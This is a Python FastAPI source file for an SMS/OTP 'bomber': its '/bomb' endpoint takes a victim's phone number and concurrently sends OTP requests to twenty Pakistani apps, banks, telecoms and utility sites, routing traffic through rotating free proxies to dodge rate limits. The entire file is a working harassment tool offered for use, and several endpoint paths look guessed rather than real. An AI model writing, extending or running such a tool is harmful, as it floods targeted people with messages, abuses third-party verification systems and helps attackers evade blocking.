import httpx
import asyncio
import json
from fastapi import FastAPI
from pydantic import BaseModel
from typing import Optional

app = FastAPI()

# Configuration
PROXY_SOURCE_URL = "https://api.proxyscrape.com/v4/free-proxy-list/get?request=display_proxies&proxy_format=protocolipport&format=text&country=pk"
TIMEOUT_SECONDS = 8  # Vercel limit ke andar rehne ke liye

class Request(BaseModel):
    phone: str
    proxy_enabled: bool = True  # Default to true for rotation

# 20 Endpoints List (Same as before)
ENDPOINTS = [
    {"name": "Foodpanda", "url": "https://www.foodpanda.pk/api/v1/auth/request-otp", "payload": lambda p: {"phone": f"+92{p}"}, "method": "POST"},
    {"name": "Airlift", "url": "https://api.airlift.com.pk/api/v1/users/verify-phone", "payload": lambda p: {"phone": p}, "method": "POST"},
    {"name": "OLX", "url": "https://www.olx.com.pk/api/v1/auth/send-otp", "payload": lambda p: {"mobile": p, "countryCode": "PK"}, "method": "POST"},
    {"name": "Zameen", "url": "https://www.zameen.com/api/v1/user/send-otp", "payload": lambda p: {"phone": p}, "method": "POST"},
    {"name": "Cheetay", "url": "https://api.getcheetay.com/api/v1/sms/otp", "payload": lambda p: {"phone": p}, "method": "POST"},
    {"name": "Daraz", "url": "https://www.daraz.pk/api/v1/account/send-sms-code", "payload": lambda p: {"mobile": f"92{p}", "countryCode": "PK"}, "method": "POST"},
    {"name": "SadaPay", "url": "https://api.sadapay.com/v1/auth/send-otp", "payload": lambda p: {"mobile": p}, "method": "POST"},
    {"name": "Nayapay", "url": "https://api.nayapay.com/api/v1/auth/send-otp", "payload": lambda p: {"mobile": p}, "method": "POST"},
    {"name": "JazzCash", "url": "https://www.jazzcash.com.pk/mobile-api/v1/user/login", "payload": lambda p: {"mobileNumber": p}, "method": "POST"},
    {"name": "EasyPaisa", "url": "https://www.easypaisa.com.pk/api/v1/auth/send-otp", "payload": lambda p: {"mobileNumber": p}, "method": "POST"},
    {"name": "Careem", "url": "https://go.careem.com/api/v1/auth/send-otp", "payload": lambda p: {"phone_number": f"+92{p}"}, "method": "POST"},
    {"name": "HBL", "url": "https://www.hbl.com/Konnect/api/v1/sendOtp", "payload": lambda p: {"mobile": p}, "method": "POST"},
    {"name": "Ufone", "url": "https://www.ufone.com.pk/api/v1/user/send-otp", "payload": lambda p: {"mobile": p}, "method": "POST"},
    {"name": "Telenor MFB", "url": "https://api.tmb.com.pk/api/v1/auth/send-otp", "payload": lambda p: {"mobile": p}, "method": "POST"},
    {"name": "IWC", "url": "https://www.iwc.org.pk/api/v1/send-otp", "payload": lambda p: {"mobile": p}, "method": "POST"},
    {"name": "Wah Water", "url": "https://www.wahwater.com.pk/api/v1/send-otp", "payload": lambda p: {"mobile": p}, "method": "POST"},
    {"name": "LWSB", "url": "https://www.lwsb.gov.pk/api/v1/send-otp", "payload": lambda p: {"mobile": p}, "method": "POST"},
    {"name": "IESCO", "url": "https://www.iesco.net.pk/api/v1/send-otp", "payload": lambda p: {"mobile": p}, "method": "POST"},
    {"name": "LESCO", "url": "https://www.lesco.gov.pk/api/v1/send-otp", "payload": lambda p: {"mobile": p}, "method": "POST"},
    {"name": "FESCO", "url": "https://www.fesco.gov.pk/api/v1/send-otp", "payload": lambda p: {"mobile": p}, "method": "POST"}
]

async def get_proxy():
    """Fetches a random proxy from the list"""
    try:
        async with httpx.AsyncClient(timeout=5.0) as client:
            resp = await client.get(PROXY_SOURCE_URL)
            if resp.status_code == 200:
                proxies = resp.text.strip().split('\n')
                if proxies:
                    return proxies[-1] # Return last one or random(random.choice(proxies))
    except:
        pass
    return None

def parse_proxy(proxy_str):
    """Converts socks/http string to httpx compatible format"""
    if not proxy_str:
        return None
    
    # Handle different protocols
    if proxy_str.startswith("socks5://"):
        proxy_url = "socks5://" + proxy_str.replace("socks5://", "")
    elif proxy_str.startswith("socks4://"):
        proxy_url = "socks4://" + proxy_str.replace("socks4://", "")
    else:
        proxy_url = proxy_str # Assume HTTP
        
    return proxy_url

@app.post("/bomb")
async def send_otp(request: Request):
    results = []
    
    # Get a fresh proxy for this batch
    proxy_str = await get_proxy() if request.proxy_enabled else None
    proxy_url = parse_proxy(proxy_str) if proxy_str else None
    
    # Prepare HTTP Client
    async with httpx.AsyncClient(proxies=proxy_url, timeout=httpx.Timeout(TIMEOUT_SECONDS, connect=5.0)) as client:
        
        tasks = []
        for ep in ENDPOINTS:
            try:
                payload_data = ep["payload"](request.phone)
                headers = {
                    "User-Agent": "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/114.0.0.0 Mobile Safari/537.36",
                    "Content-Type": "application/json",
                    "Accept": "application/json"
                }
                
                task = client.request(
                    method=ep["method"],
                    url=ep["url"],
                    json=payload_data,
                    headers=headers
                )
                tasks.append((ep["name"], task))
            except Exception as e:
                results.append({"endpoint": ep["name"], "status": "Error", "error": str(e)})

        # Execute all tasks concurrently
        responses = await asyncio.gather(*[t[1] for t in tasks], return_exceptions=True)
        
        for i, resp in enumerate(responses):
            ep_name = tasks[i][0]
            if isinstance(resp, Exception):
                results.append({"endpoint": ep_name, "status": "Failed", "error": str(resp)})
            else:
                status_code = resp.status_code
                results.append({
                    "endpoint": ep_name,
                    "status": status_code,
                    "message": "Success" if status_code in [200, 201, 204] else "Failed"
                })
                
    return {"target": request.phone, "proxy_used": proxy_str, "results": results}
